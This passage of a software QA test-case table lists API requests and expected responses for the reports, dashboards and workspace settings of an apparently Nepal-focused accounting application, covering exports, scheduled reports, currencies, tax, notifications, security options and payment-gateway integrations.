| TC-RPT-045 | Reports | Profit analysis â€” monthly trend | Owner/Admin token | 1. GET /api/reports/financials/profit-analysis?fiscalYear=2026&trend=monthly | 200, month-wise profit trend (12 months) |
| TC-RPT-046 | Reports | GST/VAT return summary | Owner/Admin token | 1. GET /api/reports/tax/vat-return-summary?fiscalYear=2026&period=06 | 200, VAT return summary: sales, purchases, output VAT, input VAT, net payable |
| TC-RPT-047 | Reports | Dashboard metrics aggregation | Owner/Admin token | 1. GET /api/reports/dashboard/metrics?workspaceId=ws-001 | 200, total revenue, total expense, net profit, AR, AP, cash balance |
| TC-RPT-048 | Reports | Dashboard metrics â€” period comparison | Owner/Admin token | 1. GET /api/reports/dashboard/metrics?fiscalYear=2026&compareWith=2025 | 200, current period metrics vs previous period with % change |
| TC-RPT-049 | Reports | Dashboard â€” revenue trend (daily) | Owner/Admin token | 1. GET /api/reports/dashboard/revenue-trend?period=week&date=2026-06-27 | 200, 7-day revenue trend data points |
| TC-RPT-050 | Reports | Dashboard â€” revenue trend (monthly) | Owner/Admin token | 1. GET /api/reports/dashboard/revenue-trend?period=month&fiscalYear=2026&month=06 | 200, June daily revenue trend |
| TC-RPT-051 | Reports | Dashboard â€” expense breakdown | Owner/Admin token | 1. GET /api/reports/dashboard/expense-breakdown?fiscalYear=2026&period=06 | 200, expense by category with percentages and chart data |
| TC-RPT-052 | Reports | Dashboard â€” top customers | Owner/Admin token | 1. GET /api/reports/dashboard/top-customers?limit=5&fiscalYear=2026 | 200, top 5 customers by revenue |
| TC-RPT-053 | Reports | Dashboard â€” cash flow summary | Owner/Admin token | 1. GET /api/reports/dashboard/cash-flow?fiscalYear=2026&period=06 | 200, opening balance, inflows, outflows, closing balance for month |
| TC-RPT-054 | Reports | Report â€” generate with non-existent template | Owner/Admin token | 1. POST /api/reports/generate {"template":"NonExistent","fiscalYear":"2026"} | 400, "Invalid report template. Must be Executive, Detailed, Minimal, or Scheduled" |
| TC-RPT-055 | Reports | Report â€” generate for fiscal year without data | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2027"} with no data | 200, report generated with zero values |
| TC-RPT-056 | Reports | Report â€” delete report | Owner/Admin token | 1. DELETE /api/reports/{reportId} | 200, report deleted |
| TC-RPT-057 | Reports | Report â€” delete non-existent | Owner/Admin token | 1. DELETE /api/reports/RPT-999 | 404, "Report RPT-999 not found" |
| TC-RPT-058 | Reports | Report â€” duplicate report generation (prevent duplicate processing) | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","period":"06"} while same report already generating | 200, returns existing in-progress report ID instead of creating new one |
| TC-RPT-059 | Reports | Materialized view â€” concurrent refresh protection | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh-all while another refresh in progress | 429, "Materialized view refresh already in progress. Retry after 5 minutes." |
| TC-RPT-060 | Reports | Materialized view â€” refresh stale data (mv_trial_balance) | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_trial_balance"} then GET trial balance | 200, trial balance now shows latest entries |
| TC-RPT-061 | Reports | Report â€” Scheduled report list | Owner/Admin token | 1. GET /api/reports/scheduled?workspaceId=ws-001 | 200, list of scheduled reports with next run time, frequency, status |
| TC-RPT-062 | Reports | Scheduled report â€” update schedule | Owner/Admin token | 1. PATCH /api/reports/scheduled/{scheduleId} {"cron":"0 0 * * 1","enabled":true} | 200, schedule updated to weekly Monday |
| TC-RPT-063 | Reports | Scheduled report â€” disable | Owner/Admin token | 1. PATCH /api/reports/scheduled/{scheduleId} {"enabled":false} | 200, schedule disabled, nextRun set to null |
| TC-RPT-064 | Reports | Scheduled report â€” delete schedule | Owner/Admin token | 1. DELETE /api/reports/scheduled/{scheduleId} | 200, schedule deleted |
| TC-RPT-065 | Reports | Report â€” get single report | Owner/Admin token | 1. GET /api/reports/{reportId} | 200, report details: template, status, generatedAt, parameters, data summary |
| TC-RPT-066 | Reports | Report â€” status "Draft" for in-progress | Owner/Admin token | 1. GET /api/reports/{reportId} for report being generated | 200, status "Draft", progress percentage |
| TC-RPT-067 | Reports | Report â€” generate Detailed with executive summary | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","includeExecutiveSummary":true} | 200, Detailed report with executive summary section |
| TC-RPT-068 | Reports | Report â€” generate Executive with charts | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","includeCharts":true} | 200, Executive report with embedded chart data |
| TC-RPT-069 | Reports | Report â€” export filtered report | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=pdf&section=executive-summary | 200, PDF with only executive summary section |
| TC-RPT-070 | Reports | Report â€” export with date range on filtered data | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=csv&startDate=2026-04-01&endDate=2026-06-30 | 200, CSV with Q2 data only |
| TC-RPT-071 | Reports | Dashboard â€” revenue by category | Owner/Admin token | 1. GET /api/reports/dashboard/revenue-by-category?fiscalYear=2026&period=06 | 200, revenue grouped by product category with amounts |
| TC-RPT-072 | Reports | Dashboard â€” expense by vendor | Owner/Admin token | 1. GET /api/reports/dashboard/expense-by-vendor?fiscalYear=2026&period=06 | 200, top vendors by expense amount |
| TC-RPT-073 | Reports | Dashboard â€” bank balance summary | Owner/Admin token | 1. GET /api/reports/dashboard/bank-balances?workspaceId=ws-001 | 200, list of all bank accounts with current balances |
| TC-RPT-074 | Reports | Report â€” generate Minimal with period comparison | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","period":"06","compareWith":"2025"} | 200, Minimal report with YoY comparison |
| TC-RPT-075 | Reports | Report â€” generate Detailed with variance analysis | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","period":"06","includeVariance":true} | 200, Detailed report with budget vs actual variance |
| TC-RPT-076 | Reports | Report â€” Executive with KPI section | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","includeKPI":true} | 200, Executive report with KPI cards (revenue, profit, margin, AR days) |
| TC-RPT-077 | Reports | Dashboard â€” profit margin trend | Owner/Admin token | 1. GET /api/reports/dashboard/profit-margin-trend?fiscalYear=2026 | 200, monthly gross profit margin and net profit margin percentages |
| TC-RPT-078 | Reports | Dashboard â€” revenue vs target | Owner/Admin token with budget configured | 1. GET /api/reports/dashboard/revenue-vs-target?fiscalYear=2026&month=06 | 200, actual revenue vs budgeted target with % achievement |
| TC-RPT-079 | Reports | Dashboard â€” expense vs budget | Owner/Admin token with budget configured | 1. GET /api/reports/dashboard/expense-vs-budget?fiscalYear=2026&month=06 | 200, actual expense vs budget with variance |
| TC-RPT-080 | Reports | Report â€” Scheduled email delivery | Owner/Admin token | 1. POST /api/reports/scheduled/{scheduleId}/email-config {"recipients":["finance@rhinopeak.com"],"subject":"Monthly Report","attachFormat":"pdf"} | 200, email configuration saved for scheduled report |
| TC-RPT-081 | Reports | Report â€” Scheduled report last run timestamp | Owner/Admin token | 1. GET /api/reports/scheduled/{scheduleId} after auto-execution | 200, "lastRunAt": "2026-07-01T00:00:00Z", "lastStatus": "Ready" |
| TC-RPT-082 | Reports | Report â€” Scheduled report next run calculated | Owner/Admin token | 1. GET /api/reports/scheduled/{scheduleId} after execution | 200, "nextRunAt" calculated based on cron schedule |
| TC-RPT-083 | Reports | Report â€” generate Executive with multiple periods | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","periods":["Q1","Q2","Q3","Q4"]} | 200, Executive report with quarterly comparison |
| TC-RPT-084 | Reports | Report â€” generate Detailed with segment analysis | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","segmentBy":"customer_type"} | 200, Detailed report segmented by customer type |
| TC-RPT-085 | Reports | Report â€” Minimal without optional parameters | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026"} | 200, Minimal report with default current period |
| TC-RPT-086 | Reports | Report â€” filtering by report ID | Owner/Admin token | 1. GET /api/reports/RPT-001 | 200, report details with all metadata |
| TC-RPT-087 | Reports | Report â€” no reports in list (first time) | Owner/Admin token | 1. GET /api/reports?workspaceId=ws-new | 200, empty array, totalPages=0 |
| TC-RPT-088 | Reports | Materialized view â€” refresh mv_profit_loss | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_profit_loss"} | 200, mv_profit_loss refreshed |
| TC-RPT-089 | Reports | Materialized view â€” refresh mv_balance_sheet | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_balance_sheet"} | 200, mv_balance_sheet refreshed |
| TC-RPT-090 | Reports | Materialized view â€” refresh mv_aged_receivables | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_aged_receivables"} | 200, mv_aged_receivables refreshed |
| TC-RPT-091 | Reports | Materialized view â€” refresh mv_stock_summary | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_stock_summary"} | 200, mv_stock_summary refreshed |
| TC-RPT-092 | Reports | Materialized view â€” invalid view name | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_invalid"} | 404, "Materialized view mv_invalid not found" |
| TC-RPT-093 | Reports | Report â€” export to PDF with custom branding | Owner/Admin token with workspace branding configured | 1. GET /api/reports/{reportId}/export?format=pdf&branding=true | 200, PDF with company logo, businessName, PAN included |
| TC-RPT-094 | Reports | Report â€” export to CSV custom delimiter | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=csv&delimiter=semicolon | 200, CSV with semicolon delimiter |
| TC-RPT-095 | Reports | Dashboard â€” sales KPIs | Owner/Admin token | 1. GET /api/reports/dashboard/sales-kpi?fiscalYear=2026&period=06 | 200, total sales, number of invoices, average invoice value, top customer |
| TC-RPT-096 | Reports | Dashboard â€” purchase KPIs | Owner/Admin token | 1. GET /api/reports/dashboard/purchase-kpi?fiscalYear=2026&period=06 | 200, total purchases, number of bills, average bill value, top supplier |
| TC-RPT-097 | Reports | Dashboard â€” tax KPIs | Owner/Admin token | 1. GET /api/reports/dashboard/tax-kpi?fiscalYear=2026&period=06 | 200, total VAT collected, total VAT paid, TDS deducted, net tax liability |
| TC-RPT-098 | Reports | Report â€” Executive export PDF | Owner/Admin token with pf-advanced-reports | 1. GET /api/reports/{reportId}/export?format=pdf (Executive template) | 200, PDF with Executive report layout |
| TC-RPT-099 | Reports | Report â€” Detailed export Excel with multiple sheets | Owner/Admin token with pf-advanced-reports | 1. GET /api/reports/{reportId}/export?format=xlsx (Detailed template) | 200, multi-sheet Excel: Summary, P&L, Balance Sheet, Ratios |
| TC-RPT-100 | Reports | Report â€” Scheduled monthly report auto-generation | Owner/Admin token | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"monthly","dayOfMonth":1,"emailTo":"admin@rhinopeak.com"} | 200, scheduled, first run at next month 1st |
| TC-RPT-101 | Reports | Report â€” Scheduled weekly report | Owner/Admin token | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"weekly","dayOfWeek":1,"emailTo":"admin@rhinopeak.com"} | 200, scheduled weekly every Monday |
| TC-RPT-102 | Reports | Report â€” Scheduled quarterly report | Owner/Admin token | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"quarterly","emailTo":"board@rhinopeak.com"} | 200, scheduled for Q1, Q2, Q3, Q4 |
| TC-RPT-103 | Reports | Report â€” Scheduled annual report | Owner/Admin token | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"annual","month":3} | 200, scheduled annually in March |
| TC-RPT-104 | Reports | Report â€” generate Minimal and verify P&L section | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026"} then GET /api/reports/{reportId}/sections/profit-loss | 200, P&L data present with revenue, expenses, net profit |
| TC-RPT-105 | Reports | Report â€” generate Minimal and verify balance sheet section | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026"} then GET /api/reports/{reportId}/sections/balance-sheet | 200, balance sheet data with assets, liabilities, equity |
| TC-RPT-106 | Reports | Report â€” generate Minimal and verify cash flow section | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026"} then GET /api/reports/{reportId}/sections/cash-flow | 200, cash flow with operating, investing, financing |
| TC-RPT-107 | Reports | Report â€” generate Minimal without Viewer permission | Viewer token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026"} | 403, Forbidden |
| TC-RPT-108 | Reports | Report â€” list with status "Draft" filter | Owner/Admin token | 1. GET /api/reports?status=Draft&workspaceId=ws-001 | 200, list of reports currently being generated |
| TC-RPT-109 | Reports | Report â€” list with status "Scheduled" filter | Owner/Admin token | 1. GET /api/reports?status=Scheduled&workspaceId=ws-001 | 200, list of scheduled reports |
| TC-RPT-110 | Reports | Materialized view â€” refresh mv_cash_flow | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_cash_flow"} | 200, mv_cash_flow refreshed |
| TC-RPT-111 | Reports | Materialized view â€” refresh mv_vat_summary | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_vat_summary"} | 200, mv_vat_summary refreshed |
| TC-RPT-112 | Reports | Materialized view â€” refresh mv_tds_summary | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_tds_summary"} | 200, mv_tds_summary refreshed |
| TC-RPT-113 | Reports | Dashboard â€” AR aging summary widget | Owner/Admin token | 1. GET /api/reports/dashboard/ar-aging?workspaceId=ws-001 | 200, aging buckets total amounts for dashboard widget |
| TC-RPT-114 | Reports | Dashboard â€” AP aging summary widget | Owner/Admin token | 1. GET /api/reports/dashboard/ap-aging?workspaceId=ws-001 | 200, aging buckets for payables |
| TC-RPT-115 | Reports | Dashboard â€” recent transactions | Owner/Admin token | 1. GET /api/reports/dashboard/recent-transactions?limit=10 | 200, last 10 journal entries with date, description, amount |
| TC-RPT-116 | Reports | Dashboard â€” quick ratio | Owner/Admin token | 1. GET /api/reports/dashboard/quick-ratio?fiscalYear=2026 | 200, quick ratio value, current assets minus inventory divided by current liabilities |
| TC-RPT-117 | Reports | Dashboard â€” current ratio | Owner/Admin token | 1. GET /api/reports/dashboard/current-ratio?fiscalYear=2026 | 200, current ratio value |
| TC-RPT-118 | Reports | Report â€” Executive export CSV | Owner/Admin token with pf-advanced-reports | 1. GET /api/reports/{reportId}/export?format=csv (Executive template) | 200, CSV with Executive level summary data |
| TC-RPT-119 | Reports | Report â€” Detailed export CSV | Owner/Admin token with pf-advanced-reports | 1. GET /api/reports/{reportId}/export?format=csv (Detailed template) | 200, CSV with detailed line items |
| TC-RPT-120 | Reports | Report â€” Scheduled execution with email | Owner/Admin token | 1. POST /api/reports/scheduled/execute-now {"scheduleId":"SCH-001"} | 200, report generated and email sent to configured recipients |
| TC-RPT-121 | Reports | Report â€” Scheduled execution history | Owner/Admin token | 1. GET /api/reports/scheduled/{scheduleId}/history | 200, list of previous runs with timestamp, status, report ID |
| TC-RPT-122 | Reports | Report â€” Scheduled execution failure notification | Owner/Admin token | 1. Simulate failed report generation for SCH-001 | 200, status updated to "Failed", notification sent to admin |
| TC-RPT-123 | Reports | Dashboard â€” year-to-date comparison chart | Owner/Admin token | 1. GET /api/reports/dashboard/ytd-comparison?fiscalYear=2026 | 200, YTD current vs YTD previous with monthly breakdown |
| TC-RPT-124 | Reports | Dashboard â€” top expense categories | Owner/Admin token | 1. GET /api/reports/dashboard/top-expense-categories?limit=5&fiscalYear=2026 | 200, top 5 expense categories with amounts |
| TC-RPT-125 | Reports | Dashboard â€” revenue vs expense trend | Owner/Admin token | 1. GET /api/reports/dashboard/revenue-expense-trend?fiscalYear=2026 | 200, monthly revenue and expense series data |
| TC-RPT-126 | Reports | Report â€” generate with custom date range | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","startDate":"2026-04-14","endDate":"2026-06-27"} | 200, report covering custom date range only |
| TC-RPT-127 | Reports | Report â€” generate with cost center filter | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","costCenterId":"CC-001"} | 200, report filtered to cost center CC-001 |
| TC-RPT-128 | Reports | Report â€” generate with branch filter | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","branchId":"BR-001"} | 200, report filtered to branch BR-001 |
| TC-RPT-129 | Reports | Report â€” generate with project filter | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","projectId":"PJ-001"} | 200, report filtered to project PJ-001 |
| TC-RPT-130 | Reports | Report â€” generate with missing required field | Owner/Admin token | 1. POST /api/reports/generate {"template":"Executive"} (missing fiscalYear) | 400, "fiscalYear is required" |
| TC-RPT-131 | Reports | Report â€” generate Detailed with account group filter | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","accountGroup":"revenue"} | 200, Detailed report for revenue accounts only |
| TC-RPT-132 | Reports | Report â€” Materialized view schedule refresh | Owner/Admin token | 1. POST /api/reports/materialized-views/schedule {"cron":"0 */6 * * *"} | 200, materialized views auto-refresh every 6 hours |
| TC-RPT-133 | Reports | Report â€” Materialized view schedule disable | Owner/Admin token | 1. POST /api/reports/materialized-views/schedule {"enabled":false} | 200, auto-refresh disabled |
| TC-RPT-134 | Reports | Report â€” Materialized view last refresh duration | Owner/Admin token | 1. GET /api/reports/materialized-views/mv_trial_balance | 200, "duration_ms": 1234, "status": "completed" |
| TC-RPT-135 | Reports | Report â€” view count for materialized views | Owner/Admin token | 1. GET /api/reports/materialized-views | 200, "total_views": 8, "stale_views": 2 |
| TC-RPT-136 | Reports | Report â€” generate Executive for different fiscal year | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2025"} | 200, Executive report for FY 2025 |
| TC-RPT-137 | Reports | Report â€” Scheduled report execution respects business hours | Owner/Admin token | 1. POST /api/reports/scheduled/{scheduleId} {"cron":"0 9 * * 1-5","timezone":"Asia/Kathmandu"} | 200, schedule set for weekdays 9 AM NPT |
| TC-RPT-138 | Reports | Report â€” Scheduled report with holiday calendar skip | Owner/Admin token | 1. PATCH /api/reports/scheduled/{scheduleId} {"skipHolidays":true,"holidayCalendar":"NP"} | 200, skip execution on Nepali public holidays |
| TC-RPT-139 | Reports | Dashboard â€” comparative P&L (current vs previous period) | Owner/Admin token | 1. GET /api/reports/dashboard/comparative-pl?basePeriod=2025-Q2&targetPeriod=2026-Q2 | 200, side-by-side P&L with amount and % change |
| TC-RPT-140 | Reports | Dashboard â€” comparative balance sheet | Owner/Admin token | 1. GET /api/reports/dashboard/comparative-bs?asOf=2026-06-30&compareWith=2025-06-30 | 200, comparative balance sheet |
| TC-RPT-141 | Reports | Report â€” generate Executive with custom logo | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","customLogo":"base64-logo"} | 200, Executive report with custom branding |
| TC-RPT-142 | Reports | Report â€” export to PDF with A4 landscape | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=pdf&pageSize=A4&orientation=landscape | 200, PDF in landscape orientation |
| TC-RPT-143 | Reports | Report â€” export to PDF with custom header text | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=pdf&headerText="Confidential" | 200, PDF with "Confidential" header |
| TC-RPT-144 | Reports | Dashboard â€” budget utilization widget | Owner/Admin token with budgets configured | 1. GET /api/reports/dashboard/budget-utilization?fiscalYear=2026 | 200, budget vs actual for top 5 accounts with % used |
| TC-RPT-145 | Reports | Dashboard â€” working capital | Owner/Admin token | 1. GET /api/reports/dashboard/working-capital?fiscalYear=2026 | 200, current assets - current liabilities, trend indicator |
| TC-RPT-146 | Reports | Report â€” generate Detailed with notes section | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","includeNotes":true} | 200, Detailed report with accounting notes and policies section |
| TC-RPT-147 | Reports | Report â€” export PDF with page numbers | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=pdf&pageNumbers=true | 200, PDF with page numbers in footer |
| TC-RPT-148 | Reports | Report â€” generate Executive with watermark | Owner/Admin token with pf-advanced-reports | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","watermark":"Draft"} | 200, Executive report with "Draft" watermark |
| TC-RPT-149 | Reports | Dashboard â€” AR turnover ratio | Owner/Admin token | 1. GET /api/reports/dashboard/ar-turnover?fiscalYear=2026 | 200, net credit sales / average AR, days in AR |
| TC-RPT-150 | Reports | Dashboard â€” inventory turnover ratio | Owner/Admin token | 1. GET /api/reports/dashboard/inventory-turnover?fiscalYear=2026 | 200, COGS / average inventory, days in inventory |

---

## Settings â€” 60 Test Cases

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|------------|-----------------|
| TC-SET-001 | Settings | Update businessName in workspace settings | Owner/Admin token | 1. PATCH /api/settings/workspace {"businessName":"RhinoPeak Pvt Ltd"} | 200, businessName updated, returned in response |
| TC-SET-002 | Settings | Update PAN number | Owner/Admin token | 1. PATCH /api/settings/workspace {"pan":"302937582"} | 200, PAN updated, format validated (9 digits) |
| TC-SET-003 | Settings | Update VAT registration number | Owner/Admin token | 1. PATCH /api/settings/workspace {"vatReg":"302937582"} | 200, VAT registration number updated |
| TC-SET-004 | Settings | Update business address | Owner/Admin token | 1. PATCH /api/settings/workspace {"address":"Durbar Marg, Kathmandu, Nepal"} | 200, address updated |
| TC-SET-005 | Settings | Update business phone number | Owner/Admin token | 1. PATCH /api/settings/workspace {"phone":"01-4XXXXXX"} | 200, phone updated |
| TC-SET-006 | Settings | Update business email | Owner/Admin token | 1. PATCH /api/settings/workspace {"email":"info@rhinopeak.com"} | 200, email updated, format validated |
| TC-SET-007 | Settings | Update logo URL | Owner/Admin token | 1. PATCH /api/settings/workspace {"logoUrl":"https://storage.rhinopeak.com/logo.png"} | 200, logo URL stored |
| TC-SET-008 | Settings | Set fiscal year start | Owner/Admin token | 1. PATCH /api/settings/workspace {"fiscalYearStart":"2026-04-01","fiscalYearEnd":"2027-03-31"} | 200, fiscal year set as 2026/27 (Apr-Mar) |
| TC-SET-009 | Settings | Change fiscal year mid-period (warning) | Owner/Admin token with existing entries in current FY | 1. PATCH /api/settings/workspace {"fiscalYearStart":"2026-07-01","fiscalYearEnd":"2027-06-30"} | 200, warning returned: "Changing fiscal year mid-period may affect reporting" |
| TC-SET-010 | Settings | Fiscal year format (YYYY/YY) | Owner/Admin token | 1. GET /api/settings/workspace | 200, "fiscalYearLabel": "2026/27", "fiscalYearShort": "26/27" |
| TC-SET-011 | Settings | Set invoice numbering prefix | Owner/Admin token | 1. PATCH /api/settings/invoice {"prefix":"INV","format":"{prefix}-{year}-{sequence}"} | 200, invoice prefix set to INV-2026-0001 format |
| TC-SET-012 | Settings | Invoice template selection | Owner/Admin token | 1. PATCH /api/settings/invoice {"template":"standard"} | 200, invoice template set to "standard" |
| TC-SET-013 | Settings | Default payment terms | Owner/Admin token | 1. PATCH /api/settings/invoice {"defaultPaymentTerms":"Net 30","dueDays":30} | 200, default terms set to Net 30 |
| TC-SET-014 | Settings | Invoice template â€” custom | Owner/Admin token | 1. PATCH /api/settings/invoice {"template":"custom","customTemplateId":"TPL-001"} | 200, custom template selected |
| TC-SET-015 | Settings | Invoice numbering â€” reset sequence | Owner/Admin token | 1. POST /api/settings/invoice/reset-sequence {"prefix":"INV","startFrom":1} | 200, sequence reset to start from 1 |
| TC-SET-016 | Settings | Set base currency (NPR) | Owner/Admin token | 1. PATCH /api/settings/workspace {"currency":"NPR","currencySymbol":"Rs."} | 200, base currency set to Nepali Rupee |
| TC-SET-017 | Settings | Add foreign currency | Owner/Admin token | 1. POST /api/settings/currencies {"currency":"USD","symbol":"$","exchangeRate":133.50} | 200, USD added as foreign currency |
| TC-SET-018 | Settings | Currency exchange rate update | Owner/Admin token | 1. PATCH /api/settings/currencies/USD {"exchangeRate":134.00} | 200, USD rate updated to 134.00 |
| TC-SET-019 | Settings | Add multiple foreign currencies | Owner/Admin token | 1. POST /api/settings/currencies {"currency":"EUR","symbol":"EUR","exchangeRate":145.75} | 200, EUR added as foreign currency |
| TC-SET-020 | Settings | Remove foreign currency | Owner/Admin token | 1. DELETE /api/settings/currencies/USD | 200, USD currency removed (if not in use) |
| TC-SET-021 | Settings | Remove currency in use by transactions | Owner/Admin token | 1. DELETE /api/settings/currencies/USD where transactions exist in USD | 400, "Cannot remove currency USD: transactions exist" |
| TC-SET-022 | Settings | Duplicate currency addition | Owner/Admin token | 1. POST /api/settings/currencies {"currency":"USD","exchangeRate":133.50} where USD already added | 400, "Currency USD already configured" |
| TC-SET-023 | Settings | Set default tax rate | Owner/Admin token | 1. PATCH /api/settings/tax {"defaultTaxRate":13,"taxName":"VAT"} | 200, default tax rate set to 13% VAT |
| TC-SET-024 | Settings | Enable/disable TDS | Owner/Admin token | 1. PATCH /api/settings/tax {"tdsEnabled":true} | 200, TDS enabled globally |
| TC-SET-025 | Settings | TDS rate configuration | Owner/Admin token | 1. PATCH /api/settings/tax {"tdsSections":[{"section":"194J","rate":10,"description":"Professional Fees"},{"section":"194C","rate":1,"description":"Contract"}]} | 200, TDS sections configured |
| TC-SET-026 | Settings | Update tax configuration mid-year | Owner/Admin token | 1. PATCH /api/settings/tax {"defaultTaxRate":15,"effectiveFrom":"2026-07-01"} | 200, tax rate change scheduled for future date |
| TC-SET-027 | Settings | Tax rate zero allowed | Owner/Admin token | 1. PATCH /api/settings/tax {"defaultTaxRate":0} | 200, default tax rate set to 0% |
| TC-SET-028 | Settings | Tax rate negative rejected | Owner/Admin token | 1. PATCH /api/settings/tax {"defaultTaxRate":-5} | 400, "Tax rate cannot be negative" |
| TC-SET-029 | Settings | Enable email notification for reports | Owner/Admin token | 1. PATCH /api/settings/notifications {"emailReports":true,"emailInvoice":true,"emailPayment":true} | 200, email notifications enabled |
| TC-SET-030 | Settings | Enable SMS notification | Owner/Admin token | 1. PATCH /api/settings/notifications {"smsInvoice":true,"smsPayment":true,"smsPhone":"+977-98XXXXXXXX"} | 200, SMS notifications enabled |
| TC-SET-031 | Settings | Disable email notification | Owner/Admin token | 1. PATCH /api/settings/notifications {"emailReports":false} | 200, email report notifications disabled |
| TC-SET-032 | Settings | Alert preferences â€” low stock alert | Owner/Admin token | 1. PATCH /api/settings/alerts {"lowStockAlert":true,"lowStockThreshold":10} | 200, low stock alert configured at threshold 10 |
| TC-SET-033 | Settings | Alert preferences â€” payment due reminder | Owner/Admin token | 1. PATCH /api/settings/alerts {"paymentDueReminder":true,"reminderDays":3} | 200, payment due reminder set for 3 days before |
| TC-SET-034 | Settings | Alert preferences â€” TDS filing reminder | Owner/Admin token | 1. PATCH /api/settings/alerts {"tdsFilingReminder":true,"reminderDays":5} | 200, TDS filing reminder set for 5 days before due date |
| TC-SET-035 | Settings | Configure password policy | Owner/Admin token | 1. PATCH /api/settings/security {"passwordPolicy":{"minLength":8,"requireSpecialChar":true,"requireNumber":true,"requireUppercase":true}} | 200, password policy updated |
| TC-SET-036 | Settings | Configure session timeout | Owner/Admin token | 1. PATCH /api/settings/security {"sessionTimeout":30,"timeoutUnit":"minutes"} | 200, session timeout set to 30 minutes |
| TC-SET-037 | Settings | Enable 2FA | Owner/Admin token | 1. PATCH /api/settings/security {"twoFactorEnabled":true,"twoFactorMethod":"authenticator"} | 200, 2FA enabled via authenticator app |
| TC-SET-038 | Settings | Disable 2FA | Owner/Admin token | 1. PATCH /api/settings/security {"twoFactorEnabled":false} | 200, 2FA disabled |
| TC-SET-039 | Settings | 2FA via SMS | Owner/Admin token | 1. PATCH /api/settings/security {"twoFactorEnabled":true,"twoFactorMethod":"sms"} | 200, 2FA enabled via SMS OTP |
| TC-SET-040 | Settings | IP whitelist for workspace access | Owner/Admin token | 1. PATCH /api/settings/security {"ipWhitelist":["103.xx.xx.xx","202.xx.xx.xx"]} | 200, IP whitelist updated |
| TC-SET-041 | Settings | Enable eSewa payment gateway | Owner/Admin token | 1. PATCH /api/settings/integrations {"esewa":{"enabled":true,"merchantId":"ESEWA-001","apiKey":"key-xxx"}} | 200, eSewa gateway enabled |
| TC-SET-042 | Settings | Enable Khalti payment gateway | Owner/Admin token | 1. PATCH /api/settings/integrations {"khalti":{"enabled":true,"merchantId":"KHALTI-001","secretKey":"sk-xxx"}} | 200, Khalti gateway enabled |
| TC-SET-043 | Settings | ConnectBank integration | Owner/Admin token | 1. PATCH /api/settings/integrations {"connectBank":{"enabled":true,"apiKey":"bk-xxx","bankAccountId":"ACC-BNK-001"}} | 200, ConnectBank integration enabled |
| TC-SET-044 | Settings | Disable payment gateway | Owner/Admin token | 1. PATCH /api/settings/integrations {"esewa":{"enabled":false}} | 200, eSewa gateway disabled |
| TC-SET-045 | Settings | Configure API webhook | Owner/Admin token | 1. POST /api/settings/webhooks {"url":"https://hooks.rhinopeak.com/callback","events":["invoice.created","payment.received"],"secret":"whsec-xxx"} | 200, webhook created, secret returned |
| TC-SET-046 | Settings | Webhook â€” test ping | Owner/Admin token | 1. POST /api/settings/webhooks/{webhookId}/test | 200, test payload sent to webhook URL, response logged |
| TC-SET-047 | Settings | Webhook â€” delete | Owner/Admin token | 1. DELETE /api/settings/webhooks/{webhookId} | 200, webhook deleted |
| TC-SET-048 | Settings | Workspace timezone configuration | Owner/Admin token | 1. PATCH /api/settings/workspace {"timezone":"Asia/Kathmandu"} | 200, timezone set to Asia/Kathmandu (UTC+5:45) |
